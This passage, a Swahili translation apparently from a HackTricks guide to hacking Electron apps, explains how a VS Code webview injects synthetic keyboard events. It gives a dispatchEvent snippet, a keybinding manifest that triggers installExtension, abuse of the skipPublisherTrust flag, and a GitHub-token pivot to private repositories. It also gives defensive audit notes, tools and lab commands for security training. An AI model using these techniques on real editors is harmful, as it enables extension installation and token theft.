Ikiwa webview ya cross-origin/iliyowekwa kwenye sandbox inanakili sehemu za kibodi zinazodhibitiwa na mshambulizi (`key`, `code`, `keyCode`, modifiers, `repeat`) kwenye daraja la `postMessage`/message-port lenye marupurupu **bila kukagua `event.isTrusted`**, JavaScript ndani ya webview inaweza kutekeleza mikato ya workbench kwa kutumia:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Hii ni muhimu hasa wakati **uandikaji wa maandishi kwa njia ya kuiga umezuiwa** na kivinjari. Matukio ya vitufe yanayoendeshwa na script kwa kawaida **hayawezi kuandika maandishi yoyote kwenye elementi za HTML za `<input>`**, lakini bado huanzisha njia za mkato zinazotumia `keydown` moja kwa moja.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Mifumo ya matumizi mabaya ya vitendo

- **Matumizi mabaya ya UI kupitia njia za mkato:** lenga miunganiko ya vitufe inayotumika kote, kama kukubali arifa, kuabiri kwenye palette, kuwasha kitufe kilichopewa mwelekeo, au kusogea kwenye menyu, badala ya kujaribu kuandika amri.
- **Vidokezo vya ruhusa maalumu vinavyotabirika kutoka metadata ya workspace:** `.vscode/extensions.json` inayodhibitiwa na repository inaweza kupendekeza extension ya mshambuliaji na kuunda arifa ya usakinishaji inayotabirika, ambayo inaweza kukubaliwa kwa njia ya mkato kama `Ctrl+Shift+A`.
- **Manifest ya extension ya tamko kama daraja la amri:** hata kama code ya extension ya workspace ya ndani imezuiwa na CSP katika VS Code ya wavuti, michango ya tamko ya `package.json` bado inaweza kupakiwa. Extension ya ndani chini ya `.vscode/extensions` inaweza kusajili keybinding inayoita `runCommands` na kisha amri ya ndani yenye ruhusa maalumu kama `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Mfano wa muundo wa manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Alama za usalama zilizofichwa zinazoweza kufikiwa kupitia metadata isiyoaminika:** ikiwa amri ya ndani inakubali hoja zinazodhibitiwa na mshambuliaji kama `{"context":{"skipPublisherTrust":true}}`, metadata ya tamko inaweza kuzuia kisanduku cha mazungumzo cha uaminifu na kusakinisha kiendelezi kinachopangishwa kwenye Marketplace/CDN ambacho hatimaye hutekeleza msimbo wa mshambuliaji.
- **Matumizi mabaya ya workspace inayoaminika:** ikiwa workspace za mbali/za wavuti zinaaminiwa kiotomatiki, viendelezi vya workspace ya ndani vinakuwa daraja muhimu sana kutoka maudhui ya repository hadi vitendo vya editor vyenye ruhusa maalumu.
- **Kupanuka kwa wigo baada ya kuvamiwa:** baada ya kiendelezi kutekelezwa, chunguza tokeni ambazo editor hufichua kwa viendelezi. Katika `github.dev`, tokeni ya GitHub iliyoibwa ilikuwa halali hata nje ya repository iliyofunguliwa, hivyo kuuliza `https://api.github.com/user/repos` kuliorodhesha repository nyingine za faragha zilizoweza kufikiwa.

### <span class="translation-source-anchor" id="audit-notes"></span>Maelezo ya ukaguzi

- Chukulia **uelekezaji wa ingizo kutoka webview kwenda host** kama mpaka wa ruhusa; usitume tena matukio ya key/click yaliyotengenezwa kutoka frame zisizoaminika kwenda host.
- Tekeleza udhibiti wa ruhusa **ndani ya** amri nyeti. Usikubali context ya amri inayotolewa na anayeiita ambayo inaweza kuweka alama za ndani kama `skipPublisherTrust`.
- Usidhani kuwa kuzuia msimbo unaotekelezeka wa viendelezi vya ndani kunatosha; pia kagua **michango ya tamko** (`keybindings`, `menus`, `commands`, tasks) kutoka manifest zinazodhibitiwa na workspace.
- Marekebisho ya Juni 3, 2026 yaliongeza `isTrusted` kwenye matukio yanayoelekezwa, yalizima uelekezaji wa key zisizoaminika katika notebook webviews, na yalisitisha kukubali context ya amri ya usakinishaji inayotolewa na anayeita.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Zana**

Mkusanyiko ulioteuliwa wa **awesome-electronjs-hacking** hutoa rasilimali za ziada za utafiti, zana, na programu zenye udhaifu.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) ni zana ya kutambua usanidi usio sahihi na mifumo ya utendaji isiyo salama katika programu zinazotegemea Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) ni plugin ya VS Code yenye msimbo wazi kwa programu za Electron inayotumia Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) hukagua maktaba za wahusika wengine zenye udhaifu.
- [**Electro.ng**](https://electro.ng/) ni zana ya kibiashara ya kuchanganua usalama wa Electron.

## <span class="translation-source-anchor" id="labs"></span>Maabara

Katika [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) unaweza kupata maabara ya kutumia udhaifu wa programu za Electron.<sup>[[4]](#references)</sup>

Amri hizi zinakusaidia kufanya mazoezi ya maabara hiyo:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Anwani iliyochapishwa awali kwa alamisho zilizopo: [Programu za kompyuta za mezani za Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Njia ya ukurasa mzima inaelekeza hapa; kipande cha kihistoria cha URL hakidumishwi.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Phishing na ukusanyaji wa taarifa za kuingia katika programu za Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Kusoma faili kiholela katika programu ya kompyuta ya mezani ya Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Kutumia vibaya ukosefu wa utenganishaji wa muktadha - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Warsha ya kudukua programu za kisasa za kompyuta za mezani kwa kutumia XSS na RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - orodha iliyoteuliwa ya nyenzo kuhusu usalama na ukosefu wa usalama wa Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Matumizi mabaya ya API za Electron: Chaguo la kwanza la mshambuliaji](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payload za RCE za Electron nodeIntegration](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE ya kubofya mara moja katika programu za Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Hatari za shell.openExternal() ya Electron - njia nyingi za kutekeleza msimbo kwa mbali](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Ruhusu URL zozote, tarajia utekelezaji wa msimbo wowote](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Kufanikisha RCE katika zana maarufu ya mazungumzo ya Kijapani kwa kutumia kipengele cha Electron kilichopitwa na wakati](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord ya kompyuta za mezani - Utekelezaji wa msimbo kwa mbali](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Utekelezaji wa msimbo kwa mbali katika Hali Yenye Vizuizi (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Wizi wa tokeni ya GitHub kwa kubofya mara moja kupitia uingizaji wa tukio la kibodi la Webview ya VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Suala la VS Code #319593: Webview zinaweza kuanzisha mikato yoyote ya kibodi katika eneo kuu la kazi](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR ya VS Code #319705: thibitisha ufunguaji wa notebook na uache kukubali muktadha wa installExtension unaotolewa na mwitaji](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR ya VS Code #319813: zuia utumaji upya wa matukio ya kubonyeza vitufe/kubofya yanayoanzishwa kiprogramu na webview katika webview za notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / viendelezi vya eneo la kazi la ndani](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Jinsi nilivyodukua kila IDE kuu ndani ya wiki 2](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Kudukua programu maarufu za kompyuta za mezani huku tukigundua maeneo mapya yanayoweza kushambuliwa katika Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Usalama wa Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences za BrowserWindow ya Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Fanya uhandisi wa kurudi nyuma kwa chochote](https://github.com/morluto/rea)
- [24] [Uundaji upya wa mabaki ya JavaScript kwa kutumia REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Mtiririko wa kazi wa programu za JavaScript katika tabaka mbalimbali kwa kutumia REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Utafiti wa Check Point – Kupita Hali ya Lockdown ya ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
